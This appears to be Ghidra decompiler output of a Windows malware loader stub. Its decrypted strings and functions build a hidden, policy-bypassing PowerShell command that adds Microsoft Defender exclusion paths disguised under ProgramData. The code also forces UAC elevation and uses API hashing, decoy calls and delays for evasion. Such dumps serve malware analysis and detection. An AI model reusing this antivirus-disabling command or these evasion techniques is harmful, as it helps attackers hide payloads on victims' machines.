/*
 * pe_stub/exclusions.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 8   range: 0x1400019b0 - 0x140004aa0
 *
 * decrypted strings in this module:
 *   0x1400019f9  "C:\ProgramData\Windows\Microsoft (+ suffix)"
 *   0x140001b75  "C:\ProgramData\Windows\Microsoft (+ suffix)"
 *   0x140001c06  "-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command ""
 *   0x140001c27  "Add-MpPreference -ExclusionPath "
 *   0x140001c45  "; Add-MpPreference -ExclusionPath "
 *   0x140001c63  """
 *   0x14000229b  "\WindowsPowerShell\v1.0\powershell.exe"
 */

/* ---- build_exclusion_path_programdata @ 0x1400019b0 ---- */
ulonglong build_exclusion_path_programdata(ushort *param_1,uint param_2)

{
  ushort uVar1;
  ushort *puVar2;
  uint uVar3;
  ulonglong in_RAX;
  short *psVar4;
  code *pcVar5;
  uint uVar6;
  ulonglong uVar7;
  short local_828;
  undefined2 local_826;
  undefined2 local_824;
  undefined2 local_822;
  undefined2 local_820;
  undefined2 local_81e;
  undefined2 local_81c;
  undefined2 local_81a;
  undefined2 local_818;
  ushort local_808;
  ushort local_806 [1023];
  
  if ((param_1 != (ushort *)0x0) && (0xf < param_2)) {
    uVar7 = 0x21;
    if (param_2 < 0x22) {
      uVar7 = (ulonglong)param_2 - 1;
    }
    in_RAX = decode_wstring(0x140005110,param_1,uVar7);
    param_1[uVar7] = 0;
    if (*param_1 != 0) {
      uVar7 = get_self_path(&local_808,0x400);
      if ((char)uVar7 == '\0') {
        local_808 = 0;
      }
      puVar2 = &local_808;
      uVar6 = 0x811c9dc5;
      uVar1 = local_808;
      while (uVar1 != 0) {
        puVar2 = puVar2 + 1;
        uVar6 = (uVar1 ^ uVar6) * 0x1000193;
        uVar1 = *puVar2;
      }
      psVar4 = (short *)get_kernel32_base();
      if ((psVar4 != (short *)0x0) &&
         (pcVar5 = (code *)resolve_export_by_ror13(psVar4,0xf791fb23), pcVar5 != (code *)0x0)) {
        uVar3 = (*pcVar5)();
        uVar6 = uVar6 ^ uVar3;
      }
      uVar6 = uVar6 ^ 0xc3ed5c99;
      local_81a = *(undefined2 *)(PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 & 0xf) * 2);
      local_81c = *(undefined2 *)
                   (PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 >> 4 & 0xf) * 2);
      local_81e = *(undefined2 *)
                   (PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 >> 8 & 0xf) * 2);
      local_820 = *(undefined2 *)
                   (PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 >> 0xc & 0xf) * 2);
      local_822 = *(undefined2 *)
                   (PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 >> 0x10 & 0xf) * 2);
      local_824 = *(undefined2 *)
                   (PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 >> 0x14 & 0xf) * 2);
      local_826 = *(undefined2 *)
                   (PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 >> 0x18 & 0xf) * 2);
      local_828 = *(short *)(PTR_u_0123456789abcdef_140006000 + (ulonglong)(uVar6 >> 0x1c) * 2);
      local_818 = 0;
      uVar7 = FUN_1400015c0(param_1,param_2,(short *)param_1,&local_828);
      return uVar7;
    }
  }
  return in_RAX & 0xffffffffffffff00;
}

/* ---- build_exclusion_path_2 @ 0x140001b40 ---- */
ulonglong build_exclusion_path_2(ushort *param_1,uint param_2)

{
  ulonglong in_RAX;
  ulonglong uVar1;
  
  if ((param_1 == (ushort *)0x0) || (param_2 == 0)) {
    return in_RAX & 0xffffffffffffff00;
  }
  if (param_2 < 0x22) {
    uVar1 = (ulonglong)param_2 - 1;
  }
  else {
    uVar1 = 0x21;
  }
  decode_wstring(0x140005110,param_1,uVar1);
  param_1[uVar1] = 0;
  return (ulonglong)(*param_1 != 0);
}

/* ---- defender_add_exclusions_powershell @ 0x140001ba0 ---- */
bool defender_add_exclusions_powershell(longlong param_1,longlong param_2,longlong param_3,short *param_4)

{
  ushort uVar1;
  undefined8 uVar2;
  int iVar3;
  longlong lVar4;
  ulonglong uVar5;
  short *psVar6;
  code *pcVar7;
  ulonglong uVar8;
  code *pcVar9;
  code *pcVar10;
  ushort *puVar11;
  uint uVar12;
  uint uVar13;
  ushort *puVar14;
  undefined8 unaff_R15;
  ushort local_res8 [4];
  undefined8 uStackX_10;
  ushort local_2ed8 [35];
  undefined2 local_2e92;
  ushort local_2e78 [33];
  undefined2 local_2e36;
  ushort local_2e18 [82];
  undefined2 local_2d74;
  ushort local_2d18 [39];
  undefined2 local_2cca;
  ushort local_2c18 [2048];
  ushort local_1c18 [1024];
  ushort local_1418 [2556];
  undefined8 uStack_20;
  
  uStack_20 = 0x140001bc0;
  lVar4 = __chkstk();
  lVar4 = -lVar4;
  if (((param_1 == 0) || (param_2 == 0)) || (param_3 == 0)) {
    return false;
  }
  *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x5e88) = unaff_R15;
  *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140001c0b;
  decode_wstring(0x1400051d0,local_2e18,0x52);
  local_2d74 = 0;
  *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140001c2c;
  decode_wstring(0x140005280,local_2e78,0x21);
  local_2e36 = 0;
  *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140001c4a;
  decode_wstring(0x1400052d0,local_2ed8,0x23);
  local_2e92 = 0;
  *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140001c68;
  decode_wstring(0x140005274,local_res8,2);
  local_res8[2] = 0;
  puVar11 = local_2e18;
  local_2c18[0] = 0;
  uVar8 = 0;
  while ((local_2e18[0] != 0 && (uVar12 = (int)uVar8 + 1, uVar12 < 0x800))) {
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    local_2e18[0] = *puVar11;
    uVar8 = (ulonglong)uVar12;
  }
  puVar11 = local_2e78;
  local_2c18[uVar8] = 0;
  while ((local_2e78[0] != 0 && (uVar12 = (int)uVar8 + 1, uVar12 < 0x800))) {
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    local_2e78[0] = *puVar11;
    uVar8 = (ulonglong)uVar12;
  }
  puVar14 = &DAT_140005318;
  puVar11 = &DAT_140005318;
  local_2c18[uVar8] = 0;
  do {
    uVar12 = (int)uVar8 + 1;
    if (0x7ff < uVar12) break;
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar8 = (ulonglong)uVar12;
  } while (*puVar11 != 0);
  uVar12 = 0;
  local_2c18[uVar8] = 0;
  while ((uVar1 = *(ushort *)(param_1 + (ulonglong)uVar12 * 2), uVar1 != 0 &&
         ((int)uVar8 + 2U < 0x800))) {
    if (uVar1 == 0x27) {
      puVar11 = &DAT_14000531c;
      do {
        uVar13 = (int)uVar8 + 1;
        if (0x7ff < uVar13) break;
        uVar1 = *puVar11;
        puVar11 = puVar11 + 1;
        local_2c18[uVar8] = uVar1;
        uVar8 = (ulonglong)uVar13;
      } while (*puVar11 != 0);
      uVar12 = uVar12 + 1;
      local_2c18[uVar8] = 0;
    }
    else {
      uVar5 = (ulonglong)((int)uVar8 + 1);
      uVar12 = uVar12 + 1;
      local_2c18[uVar8] = uVar1;
      local_2c18[uVar5] = 0;
      uVar8 = uVar5;
    }
  }
  puVar11 = &DAT_140005318;
  do {
    uVar12 = (int)uVar8 + 1;
    if (0x7ff < uVar12) break;
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar8 = (ulonglong)uVar12;
  } while (*puVar11 != 0);
  puVar11 = local_2ed8;
  local_2c18[uVar8] = 0;
  uVar1 = local_2ed8[0];
  while ((uVar1 != 0 && (uVar12 = (int)uVar8 + 1, uVar12 < 0x800))) {
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar1 = *puVar11;
    uVar8 = (ulonglong)uVar12;
  }
  puVar11 = &DAT_140005318;
  local_2c18[uVar8] = 0;
  do {
    uVar12 = (int)uVar8 + 1;
    if (0x7ff < uVar12) break;
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar8 = (ulonglong)uVar12;
  } while (*puVar11 != 0);
  uVar12 = 0;
  local_2c18[uVar8] = 0;
  while ((uVar1 = *(ushort *)(param_2 + (ulonglong)uVar12 * 2), uVar1 != 0 &&
         ((int)uVar8 + 2U < 0x800))) {
    if (uVar1 == 0x27) {
      puVar11 = &DAT_14000531c;
      do {
        uVar13 = (int)uVar8 + 1;
        if (0x7ff < uVar13) break;
        uVar1 = *puVar11;
        puVar11 = puVar11 + 1;
        local_2c18[uVar8] = uVar1;
        uVar8 = (ulonglong)uVar13;
      } while (*puVar11 != 0);
      uVar12 = uVar12 + 1;
      local_2c18[uVar8] = 0;
    }
    else {
      uVar5 = (ulonglong)((int)uVar8 + 1);
      uVar12 = uVar12 + 1;
      local_2c18[uVar8] = uVar1;
      local_2c18[uVar5] = 0;
      uVar8 = uVar5;
    }
  }
  puVar11 = &DAT_140005318;
  do {
    uVar12 = (int)uVar8 + 1;
    if (0x7ff < uVar12) break;
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar8 = (ulonglong)uVar12;
  } while (*puVar11 != 0);
  puVar11 = local_2ed8;
  local_2c18[uVar8] = 0;
  uVar1 = local_2ed8[0];
  while ((uVar1 != 0 && (uVar12 = (int)uVar8 + 1, uVar12 < 0x800))) {
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar1 = *puVar11;
    uVar8 = (ulonglong)uVar12;
  }
  puVar11 = &DAT_140005318;
  local_2c18[uVar8] = 0;
  do {
    uVar12 = (int)uVar8 + 1;
    if (0x7ff < uVar12) break;
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar8 = (ulonglong)uVar12;
  } while (*puVar11 != 0);
  uVar12 = 0;
  local_2c18[uVar8] = 0;
  while ((uVar1 = *(ushort *)(param_3 + (ulonglong)uVar12 * 2), uVar1 != 0 &&
         ((int)uVar8 + 2U < 0x800))) {
    if (uVar1 == 0x27) {
      puVar11 = &DAT_14000531c;
      do {
        uVar13 = (int)uVar8 + 1;
        if (0x7ff < uVar13) break;
        uVar1 = *puVar11;
        puVar11 = puVar11 + 1;
        local_2c18[uVar8] = uVar1;
        uVar8 = (ulonglong)uVar13;
      } while (*puVar11 != 0);
      uVar12 = uVar12 + 1;
      local_2c18[uVar8] = 0;
    }
    else {
      uVar5 = (ulonglong)((int)uVar8 + 1);
      uVar12 = uVar12 + 1;
      local_2c18[uVar8] = uVar1;
      local_2c18[uVar5] = 0;
      uVar8 = uVar5;
    }
  }
  puVar11 = &DAT_140005318;
  do {
    uVar12 = (int)uVar8 + 1;
    if (0x7ff < uVar12) break;
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    uVar8 = (ulonglong)uVar12;
  } while (*puVar11 != 0);
  local_2c18[uVar8] = 0;
  if ((param_4 != (short *)0x0) && (*param_4 != 0)) {
    puVar11 = local_2ed8;
    while ((local_2ed8[0] != 0 && (uVar12 = (int)uVar8 + 1, uVar12 < 0x800))) {
      uVar1 = *puVar11;
      puVar11 = puVar11 + 1;
      local_2c18[uVar8] = uVar1;
      local_2ed8[0] = *puVar11;
      uVar8 = (ulonglong)uVar12;
    }
    puVar11 = &DAT_140005318;
    local_2c18[uVar8] = 0;
    do {
      uVar12 = (int)uVar8 + 1;
      if (0x7ff < uVar12) break;
      uVar1 = *puVar11;
      puVar11 = puVar11 + 1;
      local_2c18[uVar8] = uVar1;
      uVar8 = (ulonglong)uVar12;
    } while (*puVar11 != 0);
    uVar12 = 0;
    local_2c18[uVar8] = 0;
    while ((uVar1 = param_4[uVar12], uVar1 != 0 && ((int)uVar8 + 2U < 0x800))) {
      if (uVar1 == 0x27) {
        puVar11 = &DAT_14000531c;
        do {
          uVar13 = (int)uVar8 + 1;
          if (0x7ff < uVar13) break;
          uVar1 = *puVar11;
          puVar11 = puVar11 + 1;
          local_2c18[uVar8] = uVar1;
          uVar8 = (ulonglong)uVar13;
        } while (*puVar11 != 0);
        uVar12 = uVar12 + 1;
        local_2c18[uVar8] = 0;
      }
      else {
        uVar5 = (ulonglong)((int)uVar8 + 1);
        uVar12 = uVar12 + 1;
        local_2c18[uVar8] = uVar1;
        local_2c18[uVar5] = 0;
        uVar8 = uVar5;
      }
    }
    do {
      uVar12 = (int)uVar8 + 1;
      if (0x7ff < uVar12) break;
      uVar1 = *puVar14;
      puVar14 = puVar14 + 1;
      local_2c18[uVar8] = uVar1;
      uVar8 = (ulonglong)uVar12;
    } while (*puVar14 != 0);
    local_2c18[uVar8] = 0;
  }
  puVar11 = local_res8;
  while ((local_res8[0] != 0 && (uVar12 = (int)uVar8 + 1, uVar12 < 0x800))) {
    uVar1 = *puVar11;
    puVar11 = puVar11 + 1;
    local_2c18[uVar8] = uVar1;
    local_res8[0] = *puVar11;
    uVar8 = (ulonglong)uVar12;
  }
  local_2c18[uVar8] = 0;
  if (local_2c18[0] != 0) {
    *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140002265;
    psVar6 = (short *)get_kernel32_base();
    if (psVar6 != (short *)0x0) {
      *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x14000227b;
      pcVar7 = (code *)resolve_export_by_ror13(psVar6,0xb8e579d7);
      if (pcVar7 != (code *)0x0) {
        *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x1400022a0;
        decode_wstring(0x140005180,local_2d18,0x27);
        local_2cca = 0;
        *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x1400022b6;
        uVar12 = (*pcVar7)(local_1c18,0x400);
        if (uVar12 - 1 < 0x3ff) {
          if (local_1c18[uVar12 - 1] != 0x5c) {
            if (0x3ff < uVar12 + 1) {
              return false;
            }
            local_1c18[uVar12 + 1] = 0;
            local_1c18[uVar12] = 0x5c;
          }
          *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x14000231b;
          uVar8 = FUN_1400015c0(local_1c18,0x400,(short *)local_1c18,(short *)local_2d18);
          if ((char)uVar8 != '\0') {
            *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140002328;
            psVar6 = (short *)get_kernel32_base();
            if (psVar6 != (short *)0x0) {
              *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140002341;
              pcVar7 = (code *)resolve_export_by_ror13(psVar6,0x16b3fe88);
              *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140002351;
              pcVar9 = (code *)resolve_export_by_ror13(psVar6,0xffd97fb);
              *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140002361;
              pcVar10 = (code *)resolve_export_by_ror13(psVar6,0xce05d9ad);
              if (((pcVar7 != (code *)0x0) && (pcVar9 != (code *)0x0)) && (pcVar10 != (code *)0x0))
              {
                uVar8 = 0;
                puVar11 = &DAT_140005324;
                local_1418[0] = 0;
                do {
                  uVar12 = (int)uVar8 + 1;
                  if (0x9ff < uVar12) break;
                  uVar1 = *puVar11;
                  puVar11 = puVar11 + 1;
                  local_1418[uVar8] = uVar1;
                  uVar8 = (ulonglong)uVar12;
                } while (*puVar11 != 0);
                local_1418[uVar8] = 0;
                puVar11 = local_1c18;
                while ((local_1c18[0] != 0 && (uVar12 = (int)uVar8 + 1, uVar12 < 0xa00))) {
                  uVar1 = *puVar11;
                  puVar11 = puVar11 + 1;
                  local_1418[uVar8] = uVar1;
                  local_1c18[0] = *puVar11;
                  uVar8 = (ulonglong)uVar12;
                }
                local_1418[uVar8] = 0;
                puVar11 = &DAT_140005328;
                do {
                  uVar12 = (int)uVar8 + 1;
                  if (0x9ff < uVar12) break;
                  uVar1 = *puVar11;
                  puVar11 = puVar11 + 1;
                  local_1418[uVar8] = uVar1;
                  uVar8 = (ulonglong)uVar12;
                } while (*puVar11 != 0);
                local_1418[uVar8] = 0;
                puVar11 = local_2c18;
                do {
                  uVar12 = (int)uVar8 + 1;
                  if (0x9ff < uVar12) break;
                  uVar1 = *puVar11;
                  puVar11 = puVar11 + 1;
                  local_1418[uVar8] = uVar1;
                  uVar8 = (ulonglong)uVar12;
                } while (*puVar11 != 0);
                local_1418[uVar8] = 0;
                *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f20) = 0;
                *(longlong *)((longlong)local_2ed8 + lVar4 + 0x2f08) =
                     (longlong)local_2ed8 + lVar4 + 0x2f10;
                *(longlong *)((longlong)local_2ed8 + lVar4 + 0x2f00) =
                     (longlong)local_2ed8 + lVar4 + 0x2f30;
                *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2ef8) = 0;
                *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2ef0) = 0;
                *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f30) = 0;
                *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f38) = 0;
                *(undefined4 *)((longlong)local_2ed8 + lVar4 + 0x2ee8) = 0x8000000;
                *(undefined4 *)((longlong)local_res8 + lVar4) = 0;
                *(undefined4 *)((longlong)local_2ed8 + lVar4 + 0x2f30) = 0x68;
                *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f10) = 0;
                *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f18) = 0;
                *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x1400024ff;
                iVar3 = (*pcVar7)(local_1c18,local_1418,0,0);
                if (iVar3 != 0) {
                  uVar2 = *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f10);
                  *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x14000250f;
                  iVar3 = (*pcVar10)(uVar2,45000);
                  uVar2 = *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f18);
                  *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x140002518;
                  (*pcVar9)(uVar2);
                  uVar2 = *(undefined8 *)((longlong)local_2ed8 + lVar4 + 0x2f10);
                  *(undefined8 *)((longlong)local_1418 + lVar4 + 0x13f8) = 0x14000251f;
                  (*pcVar9)(uVar2);
                  return iVar3 == 0;
                }
              }
            }
          }
        }
      }
    }
  }
  return false;
}

/* ---- excl_post_unpack_delay @ 0x1400047d0 ---- */
undefined8 excl_post_unpack_delay(uint param_1)

{
  int iVar1;
  int iVar2;
  short *psVar3;
  code *pcVar4;
  
                    /* 0x47d0  1  excl_post_unpack_delay */
  decoy_api_calls();
  if ((param_1 == 0) || (psVar3 = (short *)get_kernel32_base(), psVar3 == (short *)0x0)) {
    return 1;
  }
  pcVar4 = (code *)resolve_export_by_ror13(psVar3,0xf791fb23);
  if (pcVar4 != (code *)0x0) {
    iVar1 = (*pcVar4)();
    do {
      iVar2 = (*pcVar4)();
    } while ((uint)(iVar2 - iVar1) < param_1);
  }
  return 1;
}

/* ---- excl_prime_launch_scope @ 0x140004840 ---- */
undefined8
excl_prime_launch_scope(undefined2 *param_1,ulonglong param_2,undefined2 *param_3,ulonglong param_4)

{
  undefined2 *puVar1;
  longlong lVar2;
  ulonglong uVar3;
  longlong lVar4;
  ulonglong uVar5;
  ushort auStack_f423c [2];
  ulonglong auStack_f4238 [124997];
  undefined8 uStack_10;
  
                    /* 0x4840  2  excl_prime_launch_scope */
  uStack_10 = 0x140004860;
  lVar2 = __chkstk();
  lVar2 = -lVar2;
  puVar1 = *(undefined2 **)((longlong)auStack_f423c + lVar2 + 0xf5a84);
  *(undefined8 *)((longlong)auStack_f4238 + lVar2 + 0xf4228) = 0x14000487c;
  decoy_api_calls();
  *(undefined8 *)((longlong)auStack_f4238 + lVar2 + 0xf4228) = 0x14000488b;
  uVar3 = get_self_path((ushort *)((longlong)auStack_f423c + lVar2 + 0xf4254),0x400);
  if ((char)uVar3 != '\0') {
    *(undefined8 *)((longlong)auStack_f4238 + lVar2 + 0xf4228) = 0x1400048a5;
    uVar3 = build_exclusion_path_programdata((ushort *)((longlong)auStack_f423c + lVar2 + 0xf4a54),0x400);
    if ((char)uVar3 != '\0') {
      *(undefined8 *)((longlong)auStack_f4238 + lVar2 + 0xf4228) = 0x1400048bf;
      uVar3 = build_exclusion_path_2((ushort *)((longlong)auStack_f423c + lVar2 + 0xf5254),0x400);
      if ((((char)uVar3 != '\0') && (param_1 != (undefined2 *)0x0)) && (param_2 != 0)) {
        lVar4 = 0;
        if (*(short *)((longlong)auStack_f423c + lVar2 + 0xf4254) != 0) {
          uVar3 = 1;
          do {
            if (param_2 <= uVar3) {
              *param_1 = 0;
              return 0;
            }
            uVar3 = uVar3 + 1;
            param_1[lVar4] = *(undefined2 *)((longlong)auStack_f423c + lVar4 * 2 + lVar2 + 0xf4254);
            lVar4 = lVar4 + 1;
          } while (*(short *)((longlong)auStack_f423c + lVar4 * 2 + lVar2 + 0xf4254) != 0);
        }
        param_1[lVar4] = 0;
        if ((param_3 != (undefined2 *)0x0) && (param_4 != 0)) {
          lVar4 = 0;
          if (*(short *)((longlong)auStack_f423c + lVar2 + 0xf4a54) != 0) {
            uVar3 = 1;
            do {
              if (param_4 <= uVar3) {
                *param_3 = 0;
                return 0;
              }
              uVar3 = uVar3 + 1;
              param_3[lVar4] =
                   *(undefined2 *)((longlong)auStack_f423c + lVar4 * 2 + lVar2 + 0xf4a54);
              lVar4 = lVar4 + 1;
            } while (*(short *)((longlong)auStack_f423c + lVar4 * 2 + lVar2 + 0xf4a54) != 0);
          }
          param_3[lVar4] = 0;
          if ((puVar1 != (undefined2 *)0x0) &&
             (uVar3 = *(ulonglong *)((longlong)auStack_f423c + lVar2 + 0xf5a8c), uVar3 != 0)) {
            lVar4 = 0;
            if (*(short *)((longlong)auStack_f423c + lVar2 + 0xf5254) != 0) {
              uVar5 = 1;
              do {
                if (uVar3 <= uVar5) {
                  *puVar1 = 0;
                  return 0;
                }
                uVar5 = uVar5 + 1;
                puVar1[lVar4] =
                     *(undefined2 *)((longlong)auStack_f423c + lVar4 * 2 + lVar2 + 0xf5254);
                lVar4 = lVar4 + 1;
              } while (*(short *)((longlong)auStack_f423c + lVar4 * 2 + lVar2 + 0xf5254) != 0);
            }
            puVar1[lVar4] = 0;
            return 1;
          }
        }
      }
    }
  }
  return 0;
}

/* ---- excl_runtime_ps_excl_apply @ 0x1400049f0 ---- */
undefined8 excl_runtime_ps_excl_apply(longlong param_1,short *param_2,short *param_3,short *param_4)

{
  bool bVar1;
  undefined8 uVar2;
  
                    /* 0x49f0  3  excl_runtime_ps_excl_apply */
  decoy_api_calls();
  if ((((param_1 != 0) && (param_2 != (short *)0x0)) && (param_3 != (short *)0x0)) &&
     (uVar2 = is_admin(), (char)uVar2 != '\0')) {
    create_directory_tree(param_2);
    create_directory_tree(param_3);
    bVar1 = defender_add_exclusions_powershell(param_1,(longlong)param_2,(longlong)param_3,param_4);
    if (bVar1) {
      return 1;
    }
  }
  return 0;
}

/* ---- excl_runtime_uac_before_unpack @ 0x140004a70 ---- */
byte excl_runtime_uac_before_unpack(void)

{
  bool bVar1;
  undefined8 uVar2;
  
                    /* 0x4a70  4  excl_runtime_uac_before_unpack */
  decoy_api_calls();
  uVar2 = is_admin();
  if ((char)uVar2 == '\0') {
    bVar1 = relaunch_elevated_runas();
    return -bVar1 & 2;
  }
  return 1;
}

/* ---- excl_unpack_phase_allowed @ 0x140004aa0 ---- */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 excl_unpack_phase_allowed(void)

{
  ulonglong uVar1;
  
                    /* 0x4aa0  5  excl_unpack_phase_allowed */
  decoy_api_calls();
  _DAT_140006060 = 0;
  uRam0000000140006068 = 0;
  _DAT_140006070 = 0;
  uRam0000000140006078 = 0;
  _DAT_140006080 = 0;
  uRam0000000140006088 = 0;
  _DAT_140006090 = 0;
  uRam0000000140006098 = 0;
  _DAT_1400060a0 = 0;
  uRam00000001400060a8 = 0;
  _DAT_1400060b0 = 0;
  uRam00000001400060b8 = 0;
  _DAT_1400060c0 = 0;
  uRam00000001400060c8 = 0;
  _DAT_1400060d0 = 0;
  uRam00000001400060d8 = 0;
  _DAT_1400060e0 = 0;
  _DAT_1400060e8 = 0;
  _DAT_1400060ec = 0;
  DAT_1400060f0 = 0;
  uVar1 = find_payload_footer((undefined8 *)&DAT_140006060,(uint *)&DAT_1400060ec);
  if ((((char)uVar1 == '\0') || (DAT_1400060e8 == '\0')) || ((_DAT_1400060e0 & 0x1000000000) == 0))
  {
    return 0;
  }
  DAT_1400060f0 = 1;
  return 1;
}


/* exported 34 functions */

